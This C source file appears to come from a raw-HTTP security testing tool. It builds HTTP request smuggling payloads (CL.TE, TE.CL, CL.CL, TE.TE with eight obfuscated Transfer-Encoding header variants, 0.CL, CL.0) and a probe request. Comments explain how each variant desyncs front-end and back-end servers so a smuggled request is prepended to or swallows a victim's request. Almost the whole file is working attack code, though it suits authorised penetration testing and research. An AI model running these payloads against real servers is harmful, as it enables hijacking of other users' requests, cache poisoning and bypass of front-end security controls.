#include "rawhttp_/smuggle.h"

#include <stdio.h>
#include <string.h> 

#define RH_APPEND_LIT(out, lit)                                         \
    do                                                                  \
    {                                                                   \
        rh_err _e = rh_buf_append((out), (lit), sizeof(lit)-1);         \
        if (_e != RH_OK) return _e;                                     \
    } while (0)                                                         \

#define RH_APPEND_STR(out, str)                                         \
    do                                                                  \
    {                                                                   \
        rh_err _e = rh_buf_append((out), (str), strlen(str));           \
        if (_e != RH_OK) return _e;                                     \
    } while (0)                                                         \

static rh_err append_uint(rh_buf *out, unsigned long long v)
{
    char buf[32];
    int n = snprintf(buf, sizeof(buf), "%llu", v);
    if (n < 0 || (size_t)n >= sizeof(buf)) return RH_ERR_INVAL;
    return rh_buf_append(out, buf, (size_t)n);
}

rh_err rh_smuggle_parse_technique(const char *name, rh_smuggle_technique *out)
{
    if (!name || !out) return RH_ERR_INVAL;
    if (strcmp(name, "cl.te") == 0 || strcmp(name, "CL.TE") == 0)
    {
        *out = RH_SMUGGLE_CL_TE;
        return RH_OK;
    }
    if (strcmp(name, "te.cl") == 0 || strcmp(name, "TE.CL") == 0)
    {
        *out = RH_SMUGGLE_TE_CL;
        return RH_OK;
    }
    if (strcmp(name, "cl.cl") == 0 || strcmp(name, "CL.CL") == 0)
    {
        *out = RH_SMUGGLE_CL_CL;
        return RH_OK;
    }
    if (strcmp(name, "te.te") == 0 || strcmp(name, "TE.TE") == 0)
    {
        *out = RH_SMUGGLE_TE_TE;
        return RH_OK;
    }
    if (strcmp(name, "0.cl") == 0 || strcmp(name, "0.CL") == 0)
    {
        *out = RH_SMUGGLE_0_CL;
        return RH_OK;
    }
    if (strcmp(name, "cl.0") == 0 || strcmp(name, "CL.0") == 0)
    {
        *out = RH_SMUGGLE_CL_0;
        return RH_OK;
    }
    return RH_ERR_PARSE;
}

rh_err rh_smuggle_parse_obfs(const char *name, rh_te_obfs *out)
{
    if (!name || !out) return RH_ERR_INVAL;
    if (strcmp(name, "dupe") == 0)          { *out = RH_TE_OBFS_DUPE;          return RH_OK; }
    if (strcmp(name, "space-colon") == 0)   { *out = RH_TE_OBFS_SPACE_COLON;   return RH_OK; }
    if (strcmp(name, "tab") == 0)           { *out = RH_TE_OBFS_TAB_VALUE;     return RH_OK; }
    if (strcmp(name, "leading-space") == 0) { *out = RH_TE_OBFS_LEADING_SPACE; return RH_OK; }
    if (strcmp(name, "vert-tab") == 0)      { *out = RH_TE_OBFS_VERT_TAB;      return RH_OK; }
    if (strcmp(name, "bad-value") == 0)     { *out = RH_TE_OBFS_BAD_VALUE;     return RH_OK; }
    if (strcmp(name, "nl") == 0)            { *out = RH_TE_OBFS_NL_VALUE;      return RH_OK; }
    if (strcmp(name, "cr") == 0)            { *out = RH_TE_OBFS_CR_VALUE;      return RH_OK; }
    return RH_ERR_PARSE;
}

/*
 * CL.TE: front-end honors Content-Length and forwards exactly that many body bytes 
 * to the back-end; back-end honors Transfer-Encoding and stops at the terminating 0-length
 * chunk, leaving anything after it buffered as the start of the NEXT request it reads off
 * the connection - that's `smuggled`. 
 * */

static rh_err build_cl_te(const char *host_header, const char *path, const char *smuggled,
                        long cl1_override, rh_buf *out)
{
    static const char terminator[] = "0\r\n\r\n"; /* zero-length chunk = end of chunked body  */
    unsigned long long cl = cl1_override >= 0 ? (unsigned long long) cl1_override 
                                            : (sizeof(terminator)-1) + strlen(smuggled);
    RH_APPEND_LIT(out, "POST ");
    RH_APPEND_STR(out, path);
    RH_APPEND_LIT(out, " HTTP/1.1\r\nHost: ");
    RH_APPEND_STR(out, host_header);
    RH_APPEND_LIT(out, "\r\nContent-Length: ");
    
    rh_err e = append_uint(out, cl);
    if (e != RH_OK) return e;
    
    RH_APPEND_LIT(out, "\r\nTransfer-Encoding: chunked\r\n\r\n");
    RH_APPEND_LIT(out, terminator);
    RH_APPEND_STR(out, smuggled);

    return RH_OK;
}

/*
 * TE.CL: front-end honors Transfer-Encoding and processes the whole chunked body 
 * (one real chunk containing `smuggled`, then the terminating chunk); back-end honors 
 * Content-Length and reads only that many bytes - just enough to consume the chunk-size
 * line itself - leaving "{smuggled}\r\n\0\r\n\r\n" as the start of the next request it 
 * parses.
 * */

static rh_err build_te_cl(const char *host_header, const char *path, const char *smuggled,
                        long cl1_override, rh_buf *out)
{
    char hex_len[32];
    int hn = snprintf(hex_len, sizeof(hex_len), "%zx", strlen(smuggled));
    if (hn < 0 || (size_t)hn >= sizeof(hex_len)) return RH_ERR_INVAL;

    /* default CL = just enough to consume "{hex_len}\r\n" and nothing more */
    unsigned long long cl = cl1_override >= 0 ? (unsigned long long)cl1_override 
                                            : (unsigned long long)hn+2;

    RH_APPEND_LIT(out, "POST ");
    RH_APPEND_STR(out, path);
    RH_APPEND_LIT(out, " HTTP/1.1\r\nHost: ");
    RH_APPEND_STR(out, host_header);
    RH_APPEND_LIT(out, "\r\nContent-Length: ");

    rh_err e = append_uint(out, cl);
    if (e != RH_OK) return e;

    RH_APPEND_LIT(out, "\r\nTransfer-Encoding: chunked\r\n\r\n");
    RH_APPEND_STR(out, hex_len);
    RH_APPEND_LIT(out, "\r\n");
    RH_APPEND_STR(out, smuggled);
    RH_APPEND_LIT(out, "\r\n0\r\n\r\n");

    return RH_OK;
}

/*
 * CL.CL two Content-Length headers with (by default) the same, correct value - the 
 * techinque only does anything once the caller overrides one of them to disagree, which
 * is exactly why both are independently overridable rather than this function picking a
 * "sensible" mismatch on the caller's behalf.
 * */
static rh_err build_cl_cl(const char *host_header, const char *path, const char *smuggled,
                        long cl1_override, long cl2_override, rh_buf *out)
{
    unsigned long long body_len = strlen(smuggled);
    unsigned long long cl1 = cl1_override >= 0 ? (unsigned long long)cl1_override : body_len;
    unsigned long long cl2 = cl2_override >= 0 ? (unsigned long long)cl2_override : body_len;
    
    RH_APPEND_LIT(out, "POST ");
    RH_APPEND_STR(out, path);
    RH_APPEND_LIT(out, " HTTP/1.1\r\nHost: ");
    RH_APPEND_STR(out, host_header);
    RH_APPEND_LIT(out, "\r\nContent-Length: ");
    
    rh_err e = append_uint(out, cl1);
    if (e != RH_OK) return e;

    RH_APPEND_LIT(out, "\r\nContent-Length: ");

    e = append_uint(out, cl2);
    if (e != RH_OK) return e;

    RH_APPEND_LIT(out, "\r\n\r\n");
    RH_APPEND_STR(out, smuggled);

    return RH_OK;
}

/*
 * Appends the obfuscated Transfer-Encoding header line (terminated with CRLF) for the given
 * variant. Each one is designed so a strict parser treats it as a valid "chunked" TE while a
 * lenient-but-different parser either misreads the value or doesn't see a TE header at all - the
 * disagreement is the whole point. The header name/value bytes are written verbatim (CR/LF/tab
 * included where the variant calls for it), per the project's "send exactly these bytes" rule.
 */
static rh_err append_obfs_te(rh_buf *out, rh_te_obfs obfs)
{
    switch (obfs)
    {
        case RH_TE_OBFS_DUPE:          RH_APPEND_LIT(out, "Transfer-Encoding: x\r\n");          break;
        case RH_TE_OBFS_SPACE_COLON:   RH_APPEND_LIT(out, "Transfer-Encoding : chunked\r\n");   break;
        case RH_TE_OBFS_TAB_VALUE:     RH_APPEND_LIT(out, "Transfer-Encoding:\tchunked\r\n");    break;
        case RH_TE_OBFS_LEADING_SPACE: RH_APPEND_LIT(out, " Transfer-Encoding: chunked\r\n");    break;
        case RH_TE_OBFS_VERT_TAB:      RH_APPEND_LIT(out, "Transfer-Encoding:\x0bchunked\r\n");  break;
        case RH_TE_OBFS_BAD_VALUE:     RH_APPEND_LIT(out, "Transfer-Encoding: chunkedX\r\n");    break;
        case RH_TE_OBFS_NL_VALUE:      RH_APPEND_LIT(out, "Transfer-Encoding:\nchunked\r\n");    break;
        case RH_TE_OBFS_CR_VALUE:      RH_APPEND_LIT(out, "Transfer-Encoding:\rchunked\r\n");    break;
        default:                       return RH_ERR_INVAL;
    }
    return RH_OK;
}

/*
 * TE.TE: both front-end and back-end prefer Transfer-Encoding over Content-Length - so the only
 * way to desync them is to make exactly ONE of them fail to parse the TE header and fall back to
 * the (short) Content-Length. We send a clean "Transfer-Encoding: chunked" AND an obfuscated TE
 * header: the end that honors the obfuscated line reads the whole chunked body; the end that
 * chokes on it degrades to Content-Length and reads only the chunk-size line, leaving
 * "{smuggled}\r\n0\r\n\r\n" dangling as the next request - exactly the TE.CL shape, hence the same
 * default Content-Length (just enough to consume the "{hex_len}\r\n" chunk-size line).
 */
static rh_err build_te_te(const char *host_header, const char *path, const char *smuggled,
                        long cl1_override, rh_te_obfs obfs, rh_buf *out)
{
    char hex_len[32];
    int hn = snprintf(hex_len, sizeof(hex_len), "%zx", strlen(smuggled));
    if (hn < 0 || (size_t)hn >= sizeof(hex_len)) return RH_ERR_INVAL;

    unsigned long long cl = cl1_override >= 0 ? (unsigned long long)cl1_override
                                            : (unsigned long long)hn+2;

    RH_APPEND_LIT(out, "POST ");
    RH_APPEND_STR(out, path);
    RH_APPEND_LIT(out, " HTTP/1.1\r\nHost: ");
    RH_APPEND_STR(out, host_header);
    RH_APPEND_LIT(out, "\r\nContent-Length: ");

    rh_err e = append_uint(out, cl);
    if (e != RH_OK) return e;

    RH_APPEND_LIT(out, "\r\nTransfer-Encoding: chunked\r\n");
    e = append_obfs_te(out, obfs);
    if (e != RH_OK) return e;

    RH_APPEND_LIT(out, "\r\n");
    RH_APPEND_STR(out, hex_len);
    RH_APPEND_LIT(out, "\r\n");
    RH_APPEND_STR(out, smuggled);
    RH_APPEND_LIT(out, "\r\n0\r\n\r\n");

    return RH_OK;
}

/*
 * 0.CL: front-end concludes the request has NO body (length 0) - it ignores the Content-Length and
 * forwards just the headers, treating whatever follows on the connection as the start of the NEXT
 * request. The back-end honors Content-Length and reads that many bytes as the body, swallowing the
 * front-end's next forwarded request (the victim's, or our own `--probe`) into this request's body.
 * The mirror image of CL.0.
 *
 * The bytes are a plain POST carrying one Content-Length and `smuggled` as the body. We cannot make
 * the front-end ignore Content-Length from here - that is a property of the target endpoint - so the
 * builder just emits the canonical PortSwigger 0.CL shape and leaves confirmation to --probe/--timing.
 * The default Content-Length lines up exactly with `smuggled`; override it with cl1 (e.g. a value
 * LARGER than the body makes the back-end hang waiting for bytes the front-end never sends - the
 * classic timing-based 0.CL tell).
 */
static rh_err build_0_cl(const char *host_header, const char *path, const char *smuggled,
                        long cl1_override, rh_buf *out)
{
    unsigned long long cl = cl1_override >= 0 ? (unsigned long long)cl1_override
                                            : (unsigned long long)strlen(smuggled);
    RH_APPEND_LIT(out, "POST ");
    RH_APPEND_STR(out, path);
    RH_APPEND_LIT(out, " HTTP/1.1\r\nHost: ");
    RH_APPEND_STR(out, host_header);
    RH_APPEND_LIT(out, "\r\nContent-Length: ");

    rh_err e = append_uint(out, cl);
    if (e != RH_OK) return e;

    RH_APPEND_LIT(out, "\r\n\r\n");
    RH_APPEND_STR(out, smuggled);

    return RH_OK;
}

/*
 * CL.0: front-end honors Content-Length and forwards exactly that many body bytes to the back-end;
 * the back-end ignores Content-Length and treats the request as having NO body (length 0), so it
 * parses the forwarded body bytes as the START OF THE NEXT request on the connection - i.e. it runs
 * `smuggled` as a standalone request. The mirror image of 0.CL.
 *
 * The bytes are identical to 0.CL: a plain POST carrying one Content-Length and `smuggled` as the
 * body. The difference is which end is fooled (here the back-end drops the body - a property of the
 * target endpoint, e.g. a GET-style route that ignores a body) and how you confirm. Unlike 0.CL this
 * is self-contained: `smuggled` should be a complete request the back-end will answer, and the
 * default Content-Length forwards exactly it. Override with cl1 for boundary testing.
 */
static rh_err build_cl_0(const char *host_header, const char *path, const char *smuggled,
                        long cl1_override, rh_buf *out)
{
    unsigned long long cl = cl1_override >= 0 ? (unsigned long long)cl1_override
                                            : (unsigned long long)strlen(smuggled);
    RH_APPEND_LIT(out, "POST ");
    RH_APPEND_STR(out, path);
    RH_APPEND_LIT(out, " HTTP/1.1\r\nHost: ");
    RH_APPEND_STR(out, host_header);
    RH_APPEND_LIT(out, "\r\nContent-Length: ");

    rh_err e = append_uint(out, cl);
    if (e != RH_OK) return e;

    RH_APPEND_LIT(out, "\r\n\r\n");
    RH_APPEND_STR(out, smuggled);

    return RH_OK;
}

rh_err rh_smuggle_build(rh_smuggle_technique technique, const char *host_header, const char *path, const char *smuggled, long cl1_override, long cl2_override, rh_te_obfs obfs, rh_buf *out)
{
    if (!host_header || !path || !smuggled || !*smuggled || !out) return RH_ERR_INVAL;

    rh_err e = rh_buf_init(out, 0);
    if (e != RH_OK) return e;

    switch (technique)
    {
        case RH_SMUGGLE_CL_TE:
            e = build_cl_te(host_header, path, smuggled, cl1_override, out);
            break;
        case RH_SMUGGLE_TE_CL:
            e = build_te_cl(host_header, path, smuggled, cl1_override, out);
            break;
        case RH_SMUGGLE_CL_CL:
            e = build_cl_cl(host_header, path, smuggled, cl1_override, cl2_override, out);
            break;
        case RH_SMUGGLE_TE_TE:
            e = build_te_te(host_header, path, smuggled, cl1_override, obfs, out);
            break;
        case RH_SMUGGLE_0_CL:
            e = build_0_cl(host_header, path, smuggled, cl1_override, out);
            break;
        case RH_SMUGGLE_CL_0:
            e = build_cl_0(host_header, path, smuggled, cl1_override, out);
            break;
        default:
            e = RH_ERR_INVAL;
            break;
    }
    
    if (e != RH_OK) rh_buf_free(out);
    return e;
}

rh_err rh_smuggle_build_probe(const char *host_header, const char *probe_path, rh_buf *out)
{
    if (!host_header || !out) return RH_ERR_INVAL;
    const char *path = (probe_path && *probe_path) ? probe_path : "/rawhttp-probe";

    rh_err e = rh_buf_init(out, 0);
    if (e != RH_OK) return e;

    RH_APPEND_LIT(out, "GET ");
    RH_APPEND_STR(out, path);
    RH_APPEND_LIT(out, " HTTP/1.1\r\nHost: ");
    RH_APPEND_STR(out, host_header);
    RH_APPEND_LIT(out, "\r\nConnection: close\r\n\r\n");
    return RH_OK;
}

#undef RH_APPEND_LIT
#undef RH_APPEND_STR
